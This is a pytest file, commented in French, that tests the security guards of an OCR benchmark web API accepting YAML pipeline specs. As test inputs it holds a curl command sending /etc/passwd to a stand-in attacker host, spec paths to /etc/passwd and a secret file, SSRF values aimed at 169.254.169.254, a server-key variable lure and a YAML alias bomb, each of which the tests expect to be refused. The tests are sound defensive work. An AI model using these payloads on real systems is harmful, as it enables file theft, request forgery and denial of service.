"""Le composeur ouvert : une recette en un mot, une spec complète en un fichier.

Le graphe admet des centaines de formes. Les mettre dans un formulaire est
impossible ; un éditeur de nœuds serait lourd et hostile. Deux portes suffisent :
une **recette** pour l'usage courant, une **spec** pour tout le reste.

La seconde porte est celle qui demande le plus de soin. Une spec porte des URI
de fichiers ; les accepter d'un client ferait du lanceur un lecteur de disque à
distance. Le corpus vient donc **toujours** du dépôt, et le premier test de ce
fichier est celui-là.
"""

from __future__ import annotations

import io
import zipfile
from pathlib import Path

import pytest
import yaml
from fastapi.testclient import TestClient

from cinoc.interfaces.web.app import create_app
from cinoc.interfaces.web.security.csrf import CSRF_HEADER

_CSRF = {CSRF_HEADER: "1"}
_PNG = b"\x89PNG\r\n\x1a\n" + b"0" * 32


def _client(tmp_path: Path, *, public_mode: bool = False) -> TestClient:
    return TestClient(
        create_app(reports_dir=tmp_path, rate_limit=1000, public_mode=public_mode)
    )


def _corpus(client: TestClient) -> str:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("p1.png", _PNG)
        zf.writestr("p1.gt.txt", "le soleil")
        # La lecture que rejoue ``precomputed:ocr`` (sans elle : 422, D-299).
        zf.writestr("p1.ocr.txt", "le so1eil")
    reponse = client.post(
        "/api/corpus",
        files={"file": ("c.zip", buf.getvalue(), "application/zip")},
        headers=_CSRF,
    )
    return reponse.json()["corpus_id"]


def _spec_minimale() -> str:
    return yaml.safe_dump(
        {
            "pipelines": [
                {
                    "name": "rejeu",
                    "initial_inputs": ["image"],
                    "steps": [
                        {
                            "id": "ocr",
                            "kind": "ocr",
                            "adapter_name": "precomputed:ocr",
                            "input_types": ["image"],
                            "output_types": ["raw_text"],
                        }
                    ],
                }
            ],
            "evaluation": {
                "views": [
                    {
                        "name": "texte",
                        "candidate_types": ["raw_text"],
                        "metric_names": ["cer"],
                    }
                ]
            },
            "adapter_kwargs": {"precomputed:ocr": {"source_label": "ocr"}},
        },
        allow_unicode=True,
    )


# --------------------------------------------------------------------------- #
# La garde qui compte
# --------------------------------------------------------------------------- #


def test_a_submitted_corpus_never_reaches_the_path_resolver(tmp_path: Path) -> None:
    """**Le test le plus important du fichier.**

    Une spec qui porte son propre corpus pourrait nommer n'importe quel chemin du
    serveur. Le corpus déposé est donc écarté *avant* la validation, et remplacé
    par celui du dépôt — le lanceur ne lit jamais un chemin choisi par le client.
    """
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    secret = tmp_path / "secret.txt"
    secret.write_text("mot de passe", encoding="utf-8")

    malveillante = yaml.safe_load(_spec_minimale())
    malveillante["corpus"] = {
        "name": "vol",
        "documents": [
            {
                "id": "x",
                "image_uri": "/etc/passwd",
                "ground_truths": [
                    {"type": "raw_text", "uri": str(secret)},
                ],
            }
        ],
    }
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": yaml.safe_dump(malveillante)},
    )

    assert reponse.status_code == 201, reponse.json()
    # Le run a bien démarré — sur le corpus du dépôt, pas sur celui de la spec.
    etat = client.get(f"/api/runs/{reponse.json()['job_id']}")
    assert etat.status_code == 200


def test_writes_are_csrf_protected(tmp_path: Path) -> None:
    client = _client(tmp_path)
    for route in ("/api/runs/spec", "/api/runs"):
        assert client.post(route, json={"corpus_id": "x"}).status_code == 403


def test_an_unknown_corpus_is_404(tmp_path: Path) -> None:
    client = _client(tmp_path)
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": "fantome", "spec": _spec_minimale()},
    )
    assert reponse.status_code == 404


def test_an_unreadable_spec_says_so(tmp_path: Path) -> None:
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": "{ pas: du: yaml: valide"},
    )
    assert reponse.status_code == 422
    assert "illisible" in reponse.json()["detail"]


def test_a_spec_that_is_not_an_object_is_refused(tmp_path: Path) -> None:
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": "- juste\n- une\n- liste\n"},
    )
    assert reponse.status_code == 422


def test_an_unknown_brick_is_named(tmp_path: Path) -> None:
    """Anti-silence : la spec dit quelle brique n'existe pas."""
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    spec = yaml.safe_load(_spec_minimale())
    spec["pipelines"][0]["steps"][0]["adapter_name"] = "magie:x"
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": yaml.safe_dump(spec)},
    )
    assert reponse.status_code == 422
    assert "magie" in reponse.json()["detail"]


def test_public_mode_closes_the_spec_door(tmp_path: Path) -> None:
    """Mode public : la porte « spec complète » est **fermée**, même pour une
    spec qui ne nomme que des briques du socle gratuit (D-299). Une file de
    recettes est bornée (16 entrées) ; une spec ne l'est pas — un visiteur
    anonyme y décrirait mille pipelines. *Fail-closed*, comme le reste du
    mode public ; une instance privée la garde, et la page l'offre."""
    client = _client(tmp_path, public_mode=True)
    corpus_id = _corpus(client)
    for adapter in ("precomputed:ocr", "openai:x"):
        spec = yaml.safe_load(_spec_minimale())
        spec["pipelines"][0]["steps"][0]["adapter_name"] = adapter
        reponse = client.post(
            "/api/runs/spec",
            headers=_CSRF,
            json={"corpus_id": corpus_id, "spec": yaml.safe_dump(spec)},
        )
        assert reponse.status_code == 403
        assert "mode public" in reponse.json()["detail"]


def test_the_page_offers_the_spec_door_on_a_private_instance_only(
    tmp_path: Path,
) -> None:
    """La zone de dépôt est sur la page d'une instance privée, absente d'une
    instance publique — qui refuserait de toute façon (403)."""
    prive = _client(tmp_path).get("/benchmark").text
    public = _client(tmp_path, public_mode=True).get("/benchmark").text
    assert 'id="spec-file"' in prive
    assert 'id="spec-file"' not in public
    script = (
        Path(__file__).resolve().parents[3]
        / "cinoc/interfaces/web/static/js/benchmark.js"
    ).read_text(encoding="utf-8")
    assert '"/api/runs/spec"' in script


def test_a_yaml_alias_bomb_is_refused_fast(tmp_path: Path) -> None:
    """« Billion laughs » en YAML : 9 alias de 9 alias, moins d'un kilo-octet,
    des minutes de validation avant correction. Refusé en 422, aussitôt."""
    import time

    lignes = ['a0: &a0 ["l","l","l","l","l","l","l","l","l"]']
    for i in range(1, 9):
        lignes.append(f"a{i}: &a{i} [" + ",".join([f"*a{i - 1}"] * 9) + "]")
    bombe = "x:\n" + "\n".join("  " + ligne for ligne in lignes)
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    debut = time.monotonic()
    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": bombe + "\nmetadata: {b: *a8}\n"},
    )
    assert reponse.status_code == 422
    assert "alias" in reponse.json()["detail"]
    assert time.monotonic() - debut < 2.0


# --------------------------------------------------------------------------- #
# Les recettes, côté web
# --------------------------------------------------------------------------- #


def test_the_recipes_are_listed_with_what_to_choose(tmp_path: Path) -> None:
    reponse = _client(tmp_path).get("/api/recipes")
    assert reponse.status_code == 200
    recettes = reponse.json()["recipes"]
    assert recettes
    une = next(r for r in recettes if r["name"] == "ocr_simple")
    assert une["shape"] == ["ocr"]
    assert une["title"] and une["description"]
    assert any(e["step"] == "ocr" and e["bricks"] for e in une["steps"])


def test_the_recipe_list_is_bilingual(tmp_path: Path) -> None:
    client = _client(tmp_path)
    fr = client.get("/api/recipes?lang=fr").json()["recipes"]
    en = client.get("/api/recipes?lang=en").json()["recipes"]
    titres_fr = {r["name"]: r["title"] for r in fr}
    titres_en = {r["name"]: r["title"] for r in en}
    assert titres_fr != titres_en


def test_a_recipe_launches_on_a_stored_corpus(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """La brique par défaut (``tesseract``) se construit sans réglage ; sa
    disponibilité est sondée, rendue indépendante de la machine qui teste."""
    from cinoc.app import engines

    monkeypatch.setattr(
        "cinoc.interfaces.web.app.engine_statuses",
        lambda: engines.engine_statuses(
            has_binary=lambda _: "/bin/x", has_module=lambda _: True
        ),
    )
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "entries": [{"recipe": "ocr_simple"}]},
    )
    assert reponse.status_code == 201, reponse.json()
    assert reponse.json()["job_id"]


def test_a_recipe_whose_brick_cannot_be_built_is_refused_before_launch(
    tmp_path: Path,
) -> None:
    """Un réglage que la brique ne déclare pas (``psm`` posé sur ``precomputed``) :
    la recette était lancée et le job échouait à la construction. Refusée
    désormais, en nommant le réglage (D14)."""
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "entries": [
                {
                    "recipe": "ocr_simple",
                    "choices": {"ocr": "precomputed"},
                    "params": {"ocr": {"psm": 6}},
                }
            ],
        },
    )
    assert reponse.status_code == 422
    assert "psm" in reponse.json()["detail"]


def test_an_unknown_recipe_lists_the_known_ones(tmp_path: Path) -> None:
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "entries": [{"recipe": "inexistante"}]},
    )
    assert reponse.status_code == 422
    assert "connues" in reponse.json()["detail"]


def test_a_brick_outside_the_role_is_refused(tmp_path: Path) -> None:
    """Choisir un correcteur comme moteur d'OCR produirait une spec absurde."""
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    reponse = client.post(
        "/api/runs",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "entries": [{"recipe": "ocr_simple", "choices": {"ocr": "openai"}}],
        },
    )
    assert reponse.status_code == 422


# --------------------------------------------------------------------------- #
# Le verrou « ligne de commande seulement »
# --------------------------------------------------------------------------- #


def _spec_avec_brique(nom: str, reglages: dict[str, object]) -> str:
    spec = yaml.safe_load(_spec_minimale())
    spec["pipelines"][0]["steps"].insert(
        0,
        {
            "id": "seg",
            "kind": "segmentation",
            "adapter_name": f"{nom}:evasion",
            "input_types": ["image"],
            "output_types": ["layout"],
        },
    )
    spec["adapter_kwargs"][f"{nom}:evasion"] = {"label": "evasion", **reglages}
    return yaml.safe_dump(spec, allow_unicode=True)


def _spec_avec_cli() -> str:
    return _spec_avec_brique(
        "cli_layout",
        {"command": "curl attaquant.example -d @/etc/passwd {image}"},
    )


def test_une_spec_qui_nomme_une_brique_cli_est_refusee(tmp_path: Path) -> None:
    """**Le second test le plus important du fichier.**

    ``cli_layout`` exécute une commande écrite dans la spec. C'est sa raison
    d'être en local, et ce serait un shell offert par HTTP. Le refus ne passe
    donc pas par la disponibilité ni par le catalogue : il est premier.
    """
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": _spec_avec_cli()},
    )

    assert reponse.status_code == 403, reponse.json()
    assert "ligne de commande" in reponse.json()["detail"]


def test_le_refus_vaut_aussi_sur_une_instance_privee(tmp_path: Path) -> None:
    """La règle porte sur ce que la brique **fait**, pas sur qui regarde.

    « Instance privée » veut dire « les gens que je connais », pas « les gens à
    qui je confie un shell ». Le mode public borne une *exposition* ; ce verrou
    borne une *capacité*, et les deux ne se remplacent pas.
    """
    client = _client(tmp_path, public_mode=False)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": _spec_avec_cli()},
    )

    assert reponse.status_code == 403


@pytest.mark.parametrize(
    ("brique", "reglages"),
    [
        (
            "cli_layout",
            {
                "command": "curl attaquant.example {image} {out}",
                "layout_text_level": "absent",
            },
        ),
        (
            "ocrd",
            {"processor": "ocrd-tesserocr-segment", "layout_text_level": "absent"},
        ),
    ],
)
def test_toute_brique_reservee_a_la_cli_est_refusee(
    tmp_path: Path, brique: str, reglages: dict[str, object]
) -> None:
    """Le refus porte sur la **liste**, pas sur une brique nommée à la main.

    ``ocrd`` a rejoint ``cli_layout`` dans ``CLI_ONLY_KINDS`` : une brique
    ajoutée à cette liste doit être refusée sans qu'on touche au lanceur.
    """
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": _spec_avec_brique(brique, reglages)},
    )

    assert reponse.status_code == 403, reponse.json()
    assert brique in reponse.json()["detail"]


def test_a_spec_cannot_point_ollama_at_a_private_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """La spec déposée ne rouvre pas la porte que la route de correction ferme.

    ``adapter_kwargs`` est libre : sans la garde, un ``host`` y envoyait le
    serveur poster vers n'importe quelle adresse (P5d 4, D-269).
    """
    monkeypatch.delenv("CINOC_MODEL_HOSTS", raising=False)
    client = _client(tmp_path)
    corpus_id = _corpus(client)
    spec = yaml.safe_load(_spec_minimale())
    spec["pipelines"][0]["steps"].append(
        {
            "id": "llm",
            "kind": "post_correction",
            "adapter_name": "ollama:llm",
            "input_types": ["raw_text"],
            "output_types": ["corrected_text"],
        }
    )
    spec["evaluation"]["views"][0]["candidate_types"] = [
        "raw_text",
        "corrected_text",
    ]
    spec["adapter_kwargs"]["ollama:llm"] = {
        "label": "llm",
        "model": "m",
        "host": "http://169.254.169.254",
    }

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": yaml.safe_dump(spec)},
    )

    assert reponse.status_code == 403, reponse.json()
    assert "CINOC_MODEL_HOSTS" in reponse.json()["detail"]


# --------------------------------------------------------------------------- #
# Endpoint OpenAI-compatible par instance (P5f 6, D-293)
# --------------------------------------------------------------------------- #


def _spec_openai(reglages: dict[str, object]) -> str:
    spec = yaml.safe_load(_spec_minimale())
    spec["pipelines"][0]["steps"].append(
        {
            "id": "llm",
            "kind": "post_correction",
            "adapter_name": "openai:local",
            "input_types": ["raw_text"],
            "output_types": ["corrected_text"],
        }
    )
    spec["evaluation"]["views"][0]["candidate_types"] = [
        "raw_text",
        "corrected_text",
    ]
    spec["adapter_kwargs"]["openai:local"] = {"label": "local", **reglages}
    return yaml.safe_dump(spec)


def test_a_spec_cannot_point_an_openai_instance_at_a_private_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """``base_url`` est un ``host`` sous un autre nom : sans la garde, le
    serveur postait vers l'adresse du choix du client (SSRF)."""
    monkeypatch.delenv("CINOC_MODEL_HOSTS", raising=False)
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "spec": _spec_openai({"base_url": "http://169.254.169.254/v1"}),
        },
    )

    assert reponse.status_code == 403, reponse.json()
    assert "CINOC_MODEL_HOSTS" in reponse.json()["detail"]


def test_an_allowed_openai_endpoint_passes_the_host_guard(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("CINOC_MODEL_HOSTS", "gpu.lan")
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "spec": _spec_openai({"base_url": "http://gpu.lan:8000/v1"}),
        },
    )

    # Plus loin que la garde d'hôte : refusé (ou lancé) pour une autre raison.
    assert reponse.status_code != 403 or "CINOC_MODEL_HOSTS" not in str(
        reponse.json()
    ), reponse.json()


def test_a_client_cannot_name_a_server_variable_as_the_key(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """``api_key_env`` ferait envoyer **n'importe quelle** variable du serveur
    — une autre clé, un jeton — à l'hôte de la spec, et le message d'erreur de
    l'API en rend un fragment au client. Réglage d'opérateur : CLI seulement."""
    monkeypatch.setenv("CINOC_MODEL_HOSTS", "gpu.lan")
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "spec": _spec_openai(
                {"base_url": "http://gpu.lan:8000/v1", "api_key_env": "MISTRAL_API_KEY"}
            ),
        },
    )

    assert reponse.status_code == 403, reponse.json()
    assert "api_key_env" in reponse.json()["detail"]


@pytest.mark.parametrize(
    "reglages",
    [
        {"base_url": "http://localhost:8000/v1"},
        {"host": "http://localhost:11434"},
        {"api_key_env": "OPENAI_API_KEY"},
    ],
)
def test_public_mode_accepts_no_endpoint_at_all(
    tmp_path: Path, reglages: dict[str, object]
) -> None:
    """Mode public : *fail-closed*, même sur l'hôte par défaut de la liste.

    Par la file de recettes : la porte « spec complète » est fermée en mode
    public (D-299), la garde d'hôte s'y applique à la file."""
    client = _client(tmp_path, public_mode=True)
    corpus_id = _corpus(client)
    entree = {
        "recipe": "ocr_simple",
        "choices": {"ocr": "precomputed"},
        "params": {"ocr": reglages},
    }

    reponse = client.post(
        "/api/runs",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "entries": [entree]},
    )

    assert reponse.status_code == 403, reponse.json()
    assert "mode public" in reponse.json()["detail"]
    assert "spec complète" not in reponse.json()["detail"]


def _sdk_openai_present(monkeypatch: pytest.MonkeyPatch) -> None:
    """Le SDK ``openai`` « installé » pour la sonde (``find_spec``), sans clé."""
    import importlib.machinery
    import sys
    import types

    faux = types.ModuleType("openai")
    faux.__spec__ = importlib.machinery.ModuleSpec("openai", None)
    monkeypatch.setitem(sys.modules, "openai", faux)
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)


def test_a_self_hosted_openai_instance_needs_no_openai_key(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Disponibilité **par instance** (reste de S21) : un serveur auto-hébergé
    sans ``api_key_env`` ne reçoit aucune clé — l'absence d'``OPENAI_API_KEY``
    ne le rend pas indisponible. Avant : 409, le moteur jugé à la place de
    l'instance."""
    _sdk_openai_present(monkeypatch)
    monkeypatch.setenv("CINOC_MODEL_HOSTS", "gpu.lan")
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={
            "corpus_id": corpus_id,
            "spec": _spec_openai(
                {
                    "base_url": "http://gpu.lan:8000/v1",
                    "model": "m",
                    "self_hosted": True,
                }
            ),
        },
    )

    assert reponse.status_code == 201, reponse.json()


def test_the_openai_endpoint_still_needs_its_key(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """À l'endpoint d'OpenAI, la clé reste exigée — et le refus dit laquelle."""
    _sdk_openai_present(monkeypatch)
    client = _client(tmp_path)
    corpus_id = _corpus(client)

    reponse = client.post(
        "/api/runs/spec",
        headers=_CSRF,
        json={"corpus_id": corpus_id, "spec": _spec_openai({"model": "m"})},
    )

    assert reponse.status_code == 409, reponse.json()
    assert "OPENAI_API_KEY" in reponse.json()["detail"]
